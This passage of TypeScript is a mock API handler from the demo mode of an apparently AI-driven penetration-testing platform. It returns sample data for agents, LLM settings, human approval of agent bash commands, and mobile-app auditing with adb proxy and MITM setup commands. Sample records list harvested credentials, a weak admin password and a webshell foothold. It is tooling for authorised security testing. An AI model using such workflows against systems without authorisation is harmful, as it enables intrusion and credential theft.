      sample: { title: "Example Search Result", url: "https://example.com" },
    };
  if (path.startsWith("/settings/searxng")) {
    const url = `http://127.0.0.1:${mockSearxngConfig.port}`;
    if (path === "/settings/searxng" && m === "PUT") {
      mockSearxngConfig = {
        ...mockSearxngConfig,
        ...(b as Partial<typeof mockSearxngConfig>),
        enabled: mockSearxngConfig.enabled,
      };
    } else if (path === "/settings/searxng/start" && m === "POST") {
      mockSearxngRunning = true;
      mockSearxngConfig = { ...mockSearxngConfig, enabled: true };
    } else if (path === "/settings/searxng/stop" && m === "POST") {
      mockSearxngRunning = false;
      mockSearxngConfig = { ...mockSearxngConfig, enabled: false };
    }
    const active = mockSearxngRunning && mockSearxngConfig.auto_switch;
    return {
      mode: "host_venv",
      state: mockSearxngRunning ? "running" : "stopped",
      installed: true,
      running: mockSearxngRunning,
      healthy: mockSearxngRunning,
      pid: mockSearxngRunning ? 4242 : 0,
      url,
      python_bin: "/usr/bin/python3",
      python_version: "3.13.12",
      effective_proxy: mockSearxngConfig.proxy_mode === "custom" ? mockSearxngConfig.custom_proxy : "",
      data_dir: "/app/data/searxng",
      active_in_search: path === "/settings/searxng/activate" || active,
      config: mockSearxngConfig,
    };
  }
  if (path === "/settings/python/detect") return { python_interpreter: "/usr/bin/python3" };
  if (path === "/chat")
    return { reply: "（demo）我已把该建议注入为一条高优意图，work agent 会尽快执行。", mode: "hint", steered: false };
  if (path === "/gc") return { removed: 0 };

  // ── 工具执行历史 ──
  if (path === "/commands" && m === "GET") return { commands: D.commandRecords, total: D.commandRecords.length };
  if (path === "/commands/stats" && m === "GET") {
    const tally = new Map<string, { tool: string; total: number; errors: number }>();
    for (const c of D.commandRecords) {
      const tool = c.tool || "-";
      const s = tally.get(tool) ?? { tool, total: 0, errors: 0 };
      s.total++;
      if (c.is_error) s.errors++;
      tally.set(tool, s);
    }
    return { stats: [...tally.values()].sort((a, b) => b.total - a.total || a.tool.localeCompare(b.tool)) };
  }

  // ── LLM ──
  if (path === "/llm/records" && m === "GET") return { records: mockLLMRecords, total: mockLLMRecords.length };
  if (path === "/llm/records" && m === "DELETE") return { deleted: 0 };
  if (path === "/llm/records/tasks") {
    const counts = new Map<string, number>();
    for (const record of mockLLMRecords) {
      if (record.task_id) counts.set(record.task_id, (counts.get(record.task_id) ?? 0) + 1);
    }
    return { tasks: [...counts].map(([task_id, count]) => ({ task_id, count })) };
  }
  if (seg[0] === "llm" && seg[1] === "records" && seg.length === 3 && m === "GET") {
    return D.llmRecordDetail(Number(seg[2]), mockLLMRecords);
  }
  if (path === "/llm" && m === "GET") return D.llmConfig;
  if (path === "/llm" && m === "POST") return { ok: true };
  if (path === "/llm/prices" && m === "GET") {
    return {
      items: [
        {
          model: "deepseek-chat",
          input_per_million: 0.28,
          output_per_million: 0.42,
          cache_read_per_million: 0.028,
          cache_write_per_million: 0,
          offpeak_windows: [{ start: "00:30", end: "08:30" }],
          offpeak_timezone: "Asia/Shanghai",
          offpeak_weekends: true,
          offpeak_cn_holidays: true,
          offpeak_cn_workdays_as_weekend: false,
          offpeak_input_per_million: 0.14,
          offpeak_output_per_million: 0.21,
          offpeak_cache_read_per_million: 0.014,
          offpeak_cache_write_per_million: 0,
        },
      ],
    };
  }
  if (path === "/llm/prices" && m === "PUT") return { items: b.items ?? [] };
  if (path === "/llm/holidays" && m === "GET") {
    const sample = [
      { day: "2026-02-14", kind: "workday", name: "2026 春节调休补班", builtin: true },
      { day: "2026-02-15", kind: "holiday", name: "2026 春节", builtin: true },
      { day: "2026-10-01", kind: "holiday", name: "2026 国庆节", builtin: true },
      { day: "2026-10-10", kind: "workday", name: "2026 国庆节调休补班", builtin: true },
      { day: "2027-01-01", kind: "holiday", name: "2027 元旦", builtin: true },
    ];
    const reqYear = Number(q.get("year") ?? "0");
    return {
      years: [2027, 2026],
      items: reqYear > 0 ? sample.filter((x) => x.day.startsWith(String(reqYear))) : sample,
    };
  }
  if (
    (path === "/llm/holidays" && m === "POST") ||
    (path.startsWith("/llm/holidays/") && (m === "POST" || m === "DELETE"))
  )
    return { ok: true };
  if (path === "/llm/test")
    return { ok: true, latency_ms: 128, model: String(b.model ?? "claude-opus-4-8"), reply: "OK" };
  if (path === "/llm/profiles" && m === "GET") return { profiles: D.llmProfiles };
  if (path === "/llm/profiles" && m === "POST") return { id: Number(b.id) || 3 };
  if (path === "/llm/profiles/active") return { ok: true };
  if (path === "/llm/pool" && m === "GET") return D.llmPool;
  if (path === "/llm/pool/reset")
    return {
      ...D.llmPool,
      chain: D.llmPool.chain.map((c) => ({ ...c, state: "ok", half_open: false, fails: 0, cooldown_secs: 0 })),
    };
  if (path === "/llm/pool/members") {
    const items = (b.members as { profile_id?: string; priority?: number; pool_exclude?: boolean }[] | undefined) ?? [];
    const byId = new Map(items.map((x) => [String(x.profile_id ?? ""), x]));
    const nextChain = D.llmPool.chain
      .map((c) => {
        const patch = byId.get(c.profile_id);
        return patch ? { ...c, priority: patch.priority ?? c.priority, excluded: patch.pool_exclude ?? c.excluded } : c;
      })
      .sort((a, z) => {
        if (a.active !== z.active) return a.active ? -1 : 1;
        return z.priority - a.priority;
      });
    return { ...D.llmPool, chain: nextChain };
  }
  if (path === "/llm/pool/test-chain") {
    return {
      tested_at: new Date().toISOString(),
      results: D.llmPool.chain
        .filter((c) => c.active || !c.excluded)
        .map((c, idx) => ({
          profile_id: c.profile_id,
          name: c.name,
          model: c.model,
          format: c.format,
          order: idx + 1,
          active: c.active,
          ok: c.state !== "tripped",
          latency_ms: c.state === "tripped" ? 95 : 140,
          reply: c.state === "tripped" ? undefined : "OK",
          error: c.state === "tripped" ? c.last_error || "status 402" : undefined,
        })),
    };
  }
  if (seg[0] === "llm" && seg[1] === "profiles" && seg.length === 3 && m === "DELETE")
    return { deleted: Number(seg[2]) };

  // ── agents ──
  if (path === "/agents" && m === "GET") return { agents: D.agents };
  if (path === "/agents" && m === "POST")
    return {
      id: "9",
      key: String(b.key ?? "custom"),
      name: String(b.name ?? ""),
      role: "custom",
      builtin: false,
      enabled: true,
    };
  if (seg[0] === "agents" && seg.length === 2 && m === "GET") return D.agentDetail(seg[1]);
  if (seg[0] === "agents" && seg[2] === "triggers" && m === "GET") return { triggers: [] };
  if (seg[0] === "agents" && seg[2] === "prompts") return { versions: D.agentDetail(seg[1]).versions };
  if (seg[0] === "agents" && seg[2] === "variables") return { variables: D.agentDetail(seg[1]).variables };
  if (seg[0] === "agents" && seg[2] === "prompt" && seg[3] === "preview") {
    const base = String(b.template ?? "").trim() || D.agentDetail(seg[1]).prompt;
    const append = String(b.append ?? "").trim();
    const combined = append ? `${base}\n\n${append}` : base;
    return { rendered: combined.replace(/\{\{\.(\w+)\}\}/g, "«$1»") };
  }
  if (seg[0] === "agents" && seg[2] === "visibility" && m === "GET") return D.agentDetail(seg[1]).visibility;

  // ── conversations ──
  if (path === "/conversations" && m === "GET") {
    sortMockConversations();
    return {
      conversations: structuredClone(
        mockConversations.map((conversation) => ({
          ...conversation,
          running: mockRetests.some(
            (item) => item.conversation_id === conversation.id && ["pending", "running"].includes(item.status),
          ),
        })),
      ),
    };
  }
  if (path === "/conversations" && m === "POST") {
    const now = new Date().toISOString();
    const title = String(b.title ?? "").trim() || "新对话";
    const conversation: Conversation = {
      id: mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1,
      agent_key: String(b.agent_key ?? "mainagent"),
      title,
      llm_profile_id: typeof b.llm_profile_id === "number" ? b.llm_profile_id : undefined,
      pinned: false,
      created_at: now,
      updated_at: now,
    };
    mockConversations.unshift(conversation);
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "PATCH") {
    const conversation = mockConversations.find((item) => item.id === Number(seg[1]));
    if (!conversation) return {};
    if (typeof b.title === "string") conversation.title = b.title.trim();
    if (typeof b.pinned === "boolean") {
      conversation.pinned = b.pinned;
      conversation.pinned_at = b.pinned ? (conversation.pinned_at ?? new Date().toISOString()) : null;
    }
    conversation.updated_at = new Date().toISOString();
    sortMockConversations();
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    stopMockRetest(id);
    const index = mockConversations.findIndex((item) => item.id === id);
    if (index >= 0) mockConversations.splice(index, 1);
    for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
    return { deleted: id };
  }
  if (path === "/conversations/delete/batch" && m === "POST") {
    const ids = Array.isArray(b.ids)
      ? [...new Set(b.ids.map(Number).filter((id) => Number.isInteger(id) && id > 0))]
      : [];
    const items = ids.map((id) => {
      const index = mockConversations.findIndex((item) => item.id === id);
      if (index < 0) return { id, ok: false, error: "conversation not found" };
      mockConversations.splice(index, 1);
      stopMockRetest(id);
      for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
      return { id, ok: true };
    });
    return { items };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 3 && m === "GET") {
    const items = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const running = mockRetests.some(
      (item) => item.conversation_id === Number(seg[1]) && ["pending", "running"].includes(item.status),
    );
    return { items, cursor: items.length ? items[items.length - 1].seq : 0, running };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 4) {
    const msgs = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const a = msgs.find((x) => x.seq === Number(seg[3]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (seg[0] === "conversations" && seg[2] === "tokens" && seg.length === 3 && m === "GET") {
    return {
      models: [
        {
          model: "claude-opus-4-6",
          calls: 6,
          input_tokens: 48000,
          output_tokens: 3200,
          cache_read_tokens: 36000,
          cache_write_tokens: 4000,
          cost_usd: 0.42,
          priced: true,
        },
      ],
    };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && m === "POST") return { status: "ok" };
  if (seg[0] === "conversations" && seg[2] === "stop") {
    stopMockRetest(Number(seg[1]));
    return { status: "stopped" };
  }

  // ── tools ──
  if (path === "/tools" && m === "GET") return { tools: D.tools };
  if (path === "/tools/custom" && m === "POST") return { key: String(b.key ?? "custom-tool") };
  if (path === "/tools/custom/test") return { output: "（demo）工具执行输出示例。", is_error: false };

  // ── mcp ──
  if (path === "/mcp" && m === "GET")
    return { servers: D.mcpServers, guards: {}, skill_gates: { playwright: ["playwright-cli"] } };
  if (path === "/mcp/test" && m === "POST")
    return { ok: true, tool_count: 3, sample_tools: ["host_info", "search", "dns_resolve"], elapsed_ms: 35 };
  if (path === "/mcp" && m === "POST") return { id: Number(b.id) || 3, tool_count: 3 };
  if (seg[0] === "mcp" && seg[2] === "guard" && seg[3] === "reset")
    return { reset: true, server: "mock", note: "（demo）已重置熔断状态。" };
  // P25：工具级开关（demo 里直接改内存 mock，开关手感真实）
  if (seg[0] === "mcp" && seg[2] === "tools" && seg[3] === "toggle") {
    const list = D.mcpToolsById[Number(seg[1])] ?? [];
    const name = String(b.name ?? "");
    const on = b.enabled !== false;
    const t = list.find((x) => x.name === name);
    if (t) t.enabled = on;
    return { ok: true, name, enabled: on };
  }
  if (seg[0] === "mcp" && seg[2] === "tools") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg[2] === "refresh") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg.length === 2 && m === "DELETE") return { deleted: Number(seg[1]) };

  // ── scopesentry（demo：未配置）──
  if (path === "/sync/scopesentry/status")
    return { exists: false, configured: false, enabled: false, reachable: false, tools: [] };
  if (path === "/sync/scopesentry/projects") return { projects: [], tag: {} };
  if (path === "/sync/scopesentry/tasks") return { tasks: [] };
  if (path === "/sync/scopesentry/sync") return { synced: {}, companies: null, warnings: null, errors: null };

  // ── skills ──
  if (path === "/skills" && m === "GET") return { skills: D.skills };
  if (path === "/skills/missing") return { missing: D.missingSkills };
  if (seg[0] === "skills" && seg[2] === "usage") return { calls: D.skillCalls };
  if (path === "/skills" && m === "POST") return { name: String(b.name ?? "new-skill") };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length === 3) return { files: ["SKILL.md"] };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length >= 4)
    return { content: "# SKILL.md\n\n（demo）这是该 skill 的说明文件示例。", file: seg.slice(3).join("/") };

  // ── visibility ──
  if (seg[0] === "visibility" && m === "GET") return { agents: [] };

  // ── intercept ──
  if (path === "/intercept/rules" && m === "GET") return { rules: D.interceptRules };
  if (seg[0] === "intercept" && seg[1] === "rules" && seg[3] === "toggle")
    return { ok: true, enabled: b.enabled ?? true };
  if (path === "/intercept/pending" && m === "GET") {
    const pending = mockInterceptHistory.filter((r) => r.status === "pending");
    return { pending, pending_count: pending.length };
  }
  if (seg[0] === "intercept" && seg[1] === "pending" && seg[3] === "decide") {
    const id = Number(seg[2]);
    const row = mockInterceptHistory.find((r) => r.id === id) ?? mockInterceptPending.find((r) => r.id === id);
    if (row?.status !== "pending") throw new Error("审批已处理或不存在，请刷新记录");
    if (b.decision !== "allowed" && b.decision !== "denied") throw new Error("无效审批动作");
    row.status = b.decision;
    row.decided_at = new Date().toISOString();
    const detail = mockInterceptDetails[id];
    if (detail) {
      detail.effective_action = b.decision === "allowed" ? "allow" : "deny";
      detail.decision_reason = b.decision === "allowed" ? "人工允许执行" : "人工拒绝执行";
      detail.execution_status = b.decision === "allowed" ? "unknown" : "not_executed";
      detail.output = b.decision === "allowed" ? "演示模式未执行工具。" : "";
    }
    return { ok: true };
  }
  if (seg[0] === "intercept" && seg[1] === "history" && seg.length === 3) {
    const row = mockInterceptHistory.find((r) => r.id === Number(seg[2]));
    if (!row) throw new Error("审批记录不存在");
    return { ...row, audit: mockInterceptDetails[row.id] ?? null };
  }
  if (seg[0] === "intercept" && seg[1] === "pending" && seg.length === 3 && m === "GET")
    return mockInterceptPending.find((p) => p.id === Number(seg[2])) ?? null;
  if (path === "/intercept/history" || (seg[0] === "intercept" && seg[1] === "task")) {
    const status = q.get("status") || "";
    const decisionSource = q.get("decision_source") || "";
    if (status && !["pending", "allowed", "denied", "timeout"].includes(status)) throw new Error("无效审批状态");
    if (decisionSource && !["model", "rule", "unknown"].includes(decisionSource)) throw new Error("无效判定来源");
    const filtered = mockInterceptHistory.filter((row) => {
      const source =
        row.decision_source || (row.rule_id ? "rule" : row.reason?.startsWith("[模型]") ? "model" : "unknown");
      return (
        (seg[1] !== "task" || row.task_id === decodeURIComponent(seg[2])) &&
        (!status || row.status === status) &&
        (!decisionSource || source === decisionSource)
      );
    });
    if (!q.has("page") && !q.has("size") && !status && !decisionSource)
      return { items: filtered, total: filtered.length };
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size),
      total: filtered.length,
      page,
      page_size: size,
    };
  }
  if (path === "/intercept/tool-config") return { enabled_tools: ["bash"] };
  if (path === "/intercept/judge" && m === "GET")
    return {
      enabled: false,
      profile_id: 0,
      prompt: "",
      timeout_seconds: 15,
      fail_action: "allow",
      ask_timeout_seconds: 300,
      ask_timeout_action: "deny",
    };
  if (path === "/intercept/judge" && m === "PUT") return { ok: true };
  if (path === "/intercept/judge/usage" && m === "GET")
    return {
      calls: 0,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
      daily: [],
    };

  // ── 旁路提问(/btw)：demo 无旁路会话 ──
  // 必须显式命中：路径以 s 结尾会被下面的读兜底判成集合返回 []，items 就成了 undefined。
  if (seg.at(-1) === "side-questions") {
    if (m === "GET") return { items: [], current: null, next_cursor: 0, snapshot: null };
    if (m === "POST") throw new Error("演示模式不支持旁路提问");
  }

  // ── 移动 APP 测试与设备工作台（demo mock） ──
  if (path === "/apps/upload" && m === "POST") {
    return {
      samples: [
        {
          sample_path: "drafts/mock/samples/demo.apk",
          name: "demo.apk",
          size_bytes: 24 * 1024 * 1024,
          manifest: {
            sample_name: "demo.apk",
            sha256: "mock",
            size_bytes: 24 * 1024 * 1024,
            platform: "android",
            file_type: "apk",
            package_name: "com.acme.shop",
            app_name: "Acme Shop",
            version_name: "3.2.0",
            debuggable: true,
            frameworks: ["Flutter"],
            candidate_domains: ["api.acme-shop.cn"],
            url_schemes: ["acmeshop"],
            inspected_at_unix: Math.floor(Date.now() / 1000),
          },
        },
      ],
      primary: {
        sample_path: "drafts/mock/samples/demo.apk",
        name: "demo.apk",
        size_bytes: 24 * 1024 * 1024,
      },
    };
  }
  if (path === "/mobile/devices" && m === "GET") return { devices: [], adb_warning: "" };
  if (path === "/mobile/preflight" && m === "GET") {
    return { ready: true, ready_for_dynamic: false, checks: [], warnings: [] };
  }
  if (seg[0] === "mobile" && seg[1] === "devices" && seg[3] === "packages" && m === "GET") {
    return { serial: seg[2], packages: [] };
  }
  if (path === "/mobile/frida/scripts" && m === "GET") return { scripts: [] };
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "state" && m === "GET") {
    return {
      task_id: seg[1],
      app_mode: "standard",
      app_sample_paths: [],
      decompile_audit: null,
      screenshots: [],
      frida_sessions: [],
      pinning_alerts: [],
      scope_hosts: [],
      scope_filter_mode: "tag_noise",
      snapshot_mode: "",
      saved_sessions: [],
      screen_graph_summary: { total_screens: 0, total_edges: 0, unexplored_targets: 0 },
      assists: [],
      preflight: { ready: false, ready_for_dynamic: false, checks: [], warnings: [] },
      setup_info: {
        enabled: false,
        usb_reverse_cmd: "adb reverse tcp:9899 tcp:9899",
        usb_proxy_set_cmd: "adb shell settings put global http_proxy 127.0.0.1:9899",
        usb_proxy_clear_cmd: "adb shell settings delete global http_proxy && adb reverse --remove-all",
        local_mitm_port: 9899,
      },
    };
  }
  if (path === "/traffic/mobile-setup" && m === "GET") {
    return {
      enabled: false,
      usb_reverse_cmd: "adb reverse tcp:9899 tcp:9899",
      usb_proxy_set_cmd: "adb shell settings put global http_proxy 127.0.0.1:9899",
      usb_proxy_clear_cmd: "adb shell settings delete global http_proxy && adb reverse --remove-all",
      local_mitm_port: 9899,
    };
  }
  if (path === "/traffic/pinning-alerts" && m === "GET") return { alerts: [] };
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "ipc-fuzz" && m === "POST") {
    return {
      serial: "mock-usb",
      package: "com.acme.shop",
      probed_count: 2,
      accessible_count: 1,
      denied_count: 1,
      results: [],
    };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "storage-audit" && m === "POST") {
    return { serial: "mock-usb", package: "com.acme.shop", sqlite_files: [], findings: [] };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "logcat" && m === "GET") {
    return { serial: "mock-usb", package: "com.acme.shop", scanned_lines: 0, findings: [] };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "ui-crawl" && m === "POST") {
    return { serial: "mock-usb", package: "com.acme.shop", steps_executed: 0, unique_screens_visited: 0, screens: [] };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "decompile-audit" && m === "POST") {
    return {
      ok: true,
      audit: {
        package_name: "com.acme.shop",
        platform: "android",
        sample_path: "tasks/1/samples/demo.apk",
        sample_sha256: "mock-sha256",
        quality_status: "full",
        tools_used: ["jadx", "apktool"],
        decompiled_dir: "tasks/1/decompiled",
        audit_dir: "tasks/1/mobile_audit",
        java_file_count: 142,
        smali_file_count: 280,
        scanned_files: 422,
        endpoints: [],
        secrets: [],
        risks: [],
        sign_candidates: [],
      },
    };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "extract-session" && m === "POST") {
    const label = typeof b.account_label === "string" ? b.account_label : "";
    return { ok: true, account_label: label, session_name: label || "mobile_default", count: 0, extracted: [] };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "screen-graph" && m === "GET") {
    return { summary: { total_screens: 0, total_edges: 0, unexplored_targets: 0 }, graph: { screens: {}, edges: [] } };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "action-traces" && m === "GET") {
    return { traces: [] };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "snapshots" && seg.length === 4 && m === "GET") {
    return { mode: "sandbox_tar", snapshots: [] };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "snapshots" && seg.length === 4 && m === "POST") {
    const name = typeof b.name === "string" && b.name ? b.name : "baseline";
    return { ok: true, snapshot: { name, mode: "sandbox_tar", serial: "mock-usb" } };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "snapshots" && seg[4] === "reset" && m === "POST") {
    const name = typeof b.name === "string" ? b.name : "baseline";
    return { ok: true, restored: name, mode: "sandbox_tar" };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "assists" && seg.length === 4 && m === "GET") {
    return { assists: [] };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "pull-app" && m === "POST") {
    const pkg = typeof b.package === "string" ? b.package : "com.acme.shop";
    return {
      ok: true,
      sample: {
        sample_path: `tasks/${seg[1]}/samples/${pkg}.apk`,
        name: `${pkg}.apk`,
        size_bytes: 12 * 1024 * 1024,
        upload: "stored",
        inspection: "complete",
        registration: "registered",
      },
    };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "provision" && m === "POST") {
    return { ok: true, steps: [{ step: "proxy", ok: true, message: "mock provisioned" }] };
  }
  if (seg[0] === "tasks" && seg[2] === "mobile" && seg[3] === "assists" && seg[5] === "resolve" && m === "POST") {
    return {
      ok: true,
      assist: {
        id: Number(seg[4]) || 1,
        task_id: Number(seg[1]) || 1,
        device_serial: "mock-usb",
        reason: "mock assist",
        status: typeof b.status === "string" ? b.status : "resolved",
        created_at: new Date().toISOString(),
      },
      extracted_count: 0,
      woken_intents: [],
    };
  }

  if (path === "/verification-ledger" && m === "GET") {
    return {
      items: [
        {
          id: 1,
          task_id: "t-acme-web",
          task_name: "Acme 官网与后台外部渗透",
          tool: "http_request",
          command: "GET https://acme.com/admin",
          description: "后台弱口令复核",
          status: "completed",
          exit_code: 0,
          partial_tail: "200 OK - Welcome admin",
          created_at: new Date().toISOString(),
        },
      ],
      total: 1,
    };
  }

  if (path === "/loot" && m === "GET") {
    return {
      items: [
        {
          id: 1,
          kind: "credential",
          state: "active",
          created_at: new Date().toISOString(),
          task_id: 101,
          task_name: "Acme 官网与后台外部渗透",
          summary: "admin@acme.com 后台弱口令",
          username: "admin",
          fingerprint: "fp_a1b2",
          verified_count: 1,
        },
      ],
      total: 1,
      page: 1,
      size: 50,
    };
  }

  if (path === "/credential-attempts" && m === "GET") {
    return { items: [], total: 0, page: 1, size: 50 };
  }

  if (path === "/credentials" && m === "GET") {
    return {
      items: [
        {
          id: 1,
          task_id: 101,
          task_name: "Acme 官网与后台外部渗透",
          summary: "admin@acme.com 后台弱口令",
          kind: "password",
          username: "admin",
          fingerprint: "fp_a1b2",
          state: "active",
          lifecycle: "verified",
          use_count: 1,
          created_at: new Date().toISOString(),
          targets: [{ host: "acme.com", port: 443, service: "https", verified: true }],
        },
      ],
      total: 1,
      page: 1,
      size: 50,
    };
  }

  if (path === "/footholds" && m === "GET") {
    return {
      items: [
        {
          id: 1,
          task_id: 101,
          task_name: "Acme 官网与后台外部渗透",
          summary: "app-01 跳板机 WebShell",
          access: "shell",
          privilege: "www-data",
          protocol: "https",
          host: "203.0.113.10",
          port: 443,
          state: "active",
          tunnels: [],
          created_at: new Date().toISOString(),
        },
      ],
      total: 1,
      page: 1,
      size: 50,
    };
  }

  if (path === "/tunnels" && m === "GET") {
    return { items: [] };
  }

  if (path === "/api-tokens" && m === "GET") {
    return {
      items: [
        {
          id: 1,
          name: "prometheus-scraper",
          scopes: "read",
          created_at: new Date().toISOString(),
        },
      ],
    };
  }

  if (path === "/audit/events" && m === "GET") {
    return {
      items: [
        {
          id: 1,
          actor: "admin",
          method: "POST",
          path: "/api/tasks",
          status: 201,
          ip: "127.0.0.1",
          user_agent: "Mozilla/5.0",
          created_at: new Date().toISOString(),
        },
      ],
    };
  }

  if (path === "/task-schedules" && m === "GET") {
    return { schedules: [] };
  }

  if (path === "/task-categories" && m === "GET") {
    return { categories: [{ id: 1, name: "日常巡检" }] };
  }

  // ── 写操作兜底：成功但不落库 ──
  if (["POST", "PUT", "PATCH", "DELETE"].includes(m)) return { ok: true };

  // ── 读兜底：集合类给 []，其余 {} ──
  return /(\/(tasks|profiles|conversations|rules|history|projects|tokens|agents|servers|skills|tools|findings|intents)s?$)|s$/.test(
    path,
  )
    ? []
    : {};
}
